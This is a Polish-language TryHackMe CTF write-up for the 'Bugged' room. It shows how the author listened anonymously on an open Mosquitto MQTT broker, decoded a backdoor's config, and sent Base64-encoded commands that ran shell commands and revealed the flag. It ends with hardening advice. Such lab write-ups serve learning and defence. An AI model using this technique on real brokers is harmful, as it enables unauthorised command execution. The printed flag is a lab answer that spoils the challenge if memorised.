# TryHackMe – Bugged (Writeup)

- **Platforma:** TryHackMe
- **Pokój:** Bugged
- **Kategoria:** IoT / Network / MQTT
- **Adres IP celu:** `10.113.130.6`
- **Wykorzystane narzędzia:** `nmap`, `mosquitto_sub`, `mosquitto_pub`, CyberChef

---

## 1. Podsumowanie (Executive Summary)

Zadanie **Bugged** polegało na przeanalizowaniu ruchu w sieci IoT opartego o protokół **MQTT** (działający na domyślnym, nieszyfrowanym porcie `1883/tcp`). Broker MQTT dopuszczał anonimowe połączenia, co pozwoliło na subskrypcję wszystkich tematów za pomocą symbolu wieloznacznego (`#`).

Dzięki podsłuchowi przechwycono zakodowaną w Base64 konfigurację backdoora działającego na maszynie docelowej. Analiza protokołu wymiany wiadomości wykazała, że usługa przyjmuje na dedykowanym kanale (`sub_topic`) obiekty JSON zakodowane w Base64 i potrafi wykonywać polecenia powłoki systemowej (`CMD`). Wykorzystując tę funkcjonalność, wylistowano zawartość katalogu roboczego i odczytano plik `flag.txt`.

---

## 2. Rekonesans i Enumeracja

### Skanowanie portów
Wstępny skan maszyny ujawnił otwarty port **1883/tcp**, na którym działał broker **Mosquitto MQTT**:

```text
PORT     STATE SERVICE VERSION
1883/tcp open  mqtt    Mosquitto
```

### Podłączenie do brokera MQTT i nasłuch (Wildcard `#`)
W celu sprawdzenia, czy broker pozwala na anonimowy dostęp oraz czy przesyłane są na nim jakieś wiadomości, uruchomiono nasłuch na wszystkie tematy (`#`) w trybie szczegółowym (`-v`):

```bash
mosquitto_sub -h 10.113.130.6 -p 1883 -t "#" -v
```

Połączenie powiodło się bez uwierzytelniania. Na kanale `yR3gPp0r8Y/AGlaMxmHJe/qV66JF5qmH/config` przechwycono wiadomość zakodowaną w Base64:

```text
yR3gPp0r8Y/AGlaMxmHJe/qV66JF5qmH/config eyJpZCI6ImNkZDFiMWMwLTFjNDAtNGIwZi04ZTIyLTYxYjM1NzU0OGI3ZCIsInJlZ2lzdGVyZWRfY29tbWFuZHMiOlsiSEVMUCIsIkNNRCIsIlNZUyJdLCJwdWJfdG9waWMiOiJVNHZ5cU5sUXRmLzB2b3ptYVp5TFQvMTVIOVRGNkNIZy9wdWIiLCJzdWJfdG9waWMiOiJYRDJyZlI5QmV6L0dxTXBSU0VvYmgvVHZMUWVoTWcwRS9zdWIifQ==
```

### Dekodowanie konfiguracji (CyberChef)
Przechwycony ciąg Base64 wklejono do narzędzia **CyberChef** (operacja `From Base64`), uzyskując następujący obiekt JSON:

```json
{
  "id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d",
  "registered_commands": [
    "HELP",
    "CMD",
    "SYS"
  ],
  "pub_topic": "U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub",
  "sub_topic": "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub"
}
```

Z odczytanej konfiguracji wynikają kluczowe parametry komunikacji:
- **ID instancji/backdoora:** `cdd1b1c0-1c40-4b0f-8e22-61b357548b7d`
- **Obsługiwane komendy:** `HELP`, `CMD`, `SYS`
- **Kanał wyjściowy (`pub_topic`):** `U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub` – tutaj usługa publikuje odpowiedzi.
- **Kanał wejściowy (`sub_topic`):** `XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub` – tutaj usługa nasłuchuje na polecenia.

---

## 3. Analiza Protokołu Komunikacyjnego

W osobnym oknie terminala pozostawiono włączony nasłuch na kanale wyjściowym usługi (`pub_topic`) lub ogólny nasłuch `#`:

```bash
mosquitto_sub -h 10.113.130.6 -p 1883 -t "U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub" -v
```

### Pierwsza próba wysłania wiadomości (Plaintext JSON)
W pierwszej próbie opublikowano na kanale `sub_topic` niezшиfrowany (surowy) ładunek JSON:

```bash
mosquitto_pub -h 10.113.130.6 -p 1883 -t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" -m '{"id":"cdd1b1c0-1c40-4b0f-8e22-61b357548b7d", "cmd": "CMD", "arg": "id"}'
```

W odpowiedzi na kanale `pub_topic` pojawił się komunikat w Base64:

```text
U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub SW52YWxpZCBtZXNzYWdlIGZvcm1hdC4KRm9ybWF0OiBiYXNlNjQoeyJpZCI6ICI8YmFja2Rvb3IgaWQ+IiwgImNtZCI6ICI8Y29tbWFuZD4iLCAiYXJnIjogIjxhcmd1bWVudD4ifSk=
```

Po zdekodowaniu odpowiedzi w **CyberChefie** (`From Base64`) otrzymano informację o błędzie i wymaganym schemacie:

```text
Invalid message format.
Format: base64({"id": "<backdoor id>", "cmd": "<command>", "arg": "<argument>"})
```

### Wysłanie komendy `HELP` (JSON zakodowany w Base64)
Zgodnie z komunikatem błędu cały obiekt JSON musiał zostać zakodowany w Base64 przed wysłaniem.

1. **Payload JSON:**
   ```json
   {"id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d", "cmd": "HELP", "arg": ""}
   ```
2. **Zakodowano w CyberChefie (`To Base64`):**
   ```text
   eyJpZCI6ICJjZGQxYjFjMC0xYzQwLTRiMGYtOGUyMi02MWIzNTc1NDhiN2QiLCAiY21kIjogIkhFTFAiLCAiYXJnIjogIiJ9
   ```
3. **Wysłano za pomocą `mosquitto_pub`:**
   ```bash
   mosquitto_pub -h 10.113.130.6 -p 1883 -t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" -m "eyJpZCI6ICJjZGQxYjFjMC0xYzQwLTRiMGYtOGUyMi02MWIzNTc1NDhiN2QiLCAiY21kIjogIkhFTFAiLCAiYXJnIjogIiJ9"
   ```

Po odkodowaniu odpowiedzi z kanału `pub_topic` w CyberChefie otrzymano dokumentację komend:

```json
{
  "id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d",
  "response": "Message format:\n Base64({\n \"id\": \"<Backdoor ID>\",\n \"cmd\": \"<Command>\",\n \"arg\": \"<arg>\",\n })\n\nCommands:\n HELP: Display help message (takes no arg)\n CMD: Run a shell command\n SYS: Return system information (takes no arg)\n"
}
```

---

## 4. Eksploatacja i Zdobycie Flagi

Komenda `CMD` pozwala na bezpośrednie uruchamianie poleceń powłoki systemowej przekazywanych w polu `arg`.

### Krok 1: Sprawdzenie kontekstu użytkownika (`id`)
1. **Payload JSON:**
   ```json
   {"id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d", "cmd": "CMD", "arg": "id"}
   ```
2. **Base64 (CyberChef `To Base64`):**
   ```text
   eyJpZCI6ICJjZGQxYjFjMC0xYzQwLTRiMGYtOGUyMi02MWIzNTc1NDhiN2QiLCAiY21kIjogIkNNRCIsICJhcmciOiAiaWQifQ==
   ```
3. **Wysłanie wiadomości:**
   ```bash
   mosquitto_pub -h 10.113.130.6 -p 1883 -t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" -m "eyJpZCI6ICJjZGQxYjFjMC0xYzQwLTRiMGYtOGUyMi02MWIzNTc1NDhiN2QiLCAiY21kIjogIkNNRCIsICJhcmciOiAiaWQifQ=="
   ```
4. **Odkodowana odpowiedź:**
   ```text
   uid=1000(challenge) gid=1000(challenge) groups=1000(challenge)
   ```

### Krok 2: Wylistowanie plików w bieżącym katalogu (`ls`)
1. **Payload JSON:**
   ```json
   {"id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d", "cmd": "CMD", "arg": "ls"}
   ```
2. **Base64 (CyberChef `To Base64`):**
   ```text
   eyJpZCI6ICJjZGQxYjFjMC0xYzQwLTRiMGYtOGUyMi02MWIzNTc1NDhiN2QiLCAiY21kIjogIkNNRCIsICJhcmciOiAibHMifQ==
   ```
3. **Wysłanie wiadomości:**
   ```bash
   mosquitto_pub -h 10.113.130.6 -p 1883 -t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" -m "eyJpZCI6ICJjZGQxYjFjMC0xYzQwLTRiMGYtOGUyMi02MWIzNTc1NDhiN2QiLCAiY21kIjogIkNNRCIsICJhcmciOiAibHMifQ=="
   ```
4. **Odkodowana odpowiedź:**
   W katalogu roboczym znajdował się plik `flag.txt`.

### Krok 3: Odczytanie flagi (`cat flag.txt`)
1. **Payload JSON:**
   ```json
   {"id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d", "cmd": "CMD", "arg": "cat flag.txt"}
   ```
2. **Base64 (CyberChef `To Base64`):**
   ```text
   eyJpZCI6ICJjZGQxYjFjMC0xYzQwLTRiMGYtOGUyMi02MWIzNTc1NDhiN2QiLCAiY21kIjogIkNNRCIsICJhcmciOiAiY2F0IGZsYWcudHh0In0=
   ```
3. **Wysłanie wiadomości:**
   ```bash
   mosquitto_pub -h 10.113.130.6 -p 1883 -t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" -m "eyJpZCI6ICJjZGQxYjFjMC0xYzQwLTRiMGYtOGUyMi02MWIzNTc1NDhiN2QiLCAiY21kIjogIkNNRCIsICJhcmciOiAiY2F0IGZsYWcudHh0In0="
   ```
4. **Odkodowana odpowiedź (Flaga):**
   ```text
   flag{18d44fc0707ac8dc8be45bb83db54013}
   ```

---

## 5. Zestawienie wszystkich użytych komend

| Etap | Narzędzie / Komenda | Cel |
| :--- | :--- | :--- |
| **1. Nasłuch ogólny** | `mosquitto_sub -h 10.113.130.6 -p 1883 -t "#" -v` | Podsłuch wszystkich tematów na brokerze i przechwycenie konfiguracji z `/config` |
| **2. Nasłuch odpowiedzi** | `mosquitto_sub -h 10.113.130.6 -p 1883 -t "U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub" -v` | Odbieranie odpowiedzi zwracanych przez backdoora |
| **3. Test formatu** | `mosquitto_pub -h 10.113.130.6 -p 1883 -t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" -m '{"id":"cdd1b1c0-1c40-4b0f-8e22-61b357548b7d", "cmd": "CMD", "arg": "id"}'` | Wywołanie błędu walidacji, który ujawnił wymóg kodowania Base64 |
| **4. Wywołanie `HELP`** | `mosquitto_pub -h 10.113.130.6 -p 1883 -t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" -m "<BASE64_HELP>"` | Pobranie opisu dostępnych komend (`HELP`, `CMD`, `SYS`) |
| **5. Wykonanie `id`** | `mosquitto_pub -h 10.113.130.6 -p 1883 -t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" -m "<BASE64_ID>"` | Potwierdzenie wykonania kodu jako `uid=1000(challenge)` |
| **6. Wykonanie `ls`** | `mosquitto_pub -h 10.113.130.6 -p 1883 -t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" -m "<BASE64_LS>"` | Zlokalizowanie pliku `flag.txt` |
| **7. Wykonanie `cat flag.txt`** | `mosquitto_pub -h 10.113.130.6 -p 1883 -t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" -m "<BASE64_CAT_FLAG>"` | Odczytanie flagi końcowej |

---

## 6. Wnioski i Remediacja (Securing MQTT)

1. **Wyłączenie anonimowego dostępu:** W konfiguracji brokera Mosquitto należy ustawić `allow_anonymous false` oraz wymusić uwierzytelnianie (login/hasło lub certyfikaty klienckie).
2. **Kontrola dostępu (ACL):** Wdrożenie reguł ACL ograniczających dostęp klientów wyłącznie do przypisanych im tematów oraz zablokowanie globalnej subskrypcji wildcard (`#`) dla nieuprzywilejowanych użytkowników.
3. **Szyfrowanie ruchu (MQTTS / TLS):** Przeniesienie usługi z nieszyfrowanego portu `1883` na port `8883` z użyciem TLS.
4. **Walidacja i eliminacja wykonywania poleceń powłoki:** Nigdy nie należy przekazywać niezaufanych danych z kolejki komunikatów bezpośrednio do powłoki systemowej.
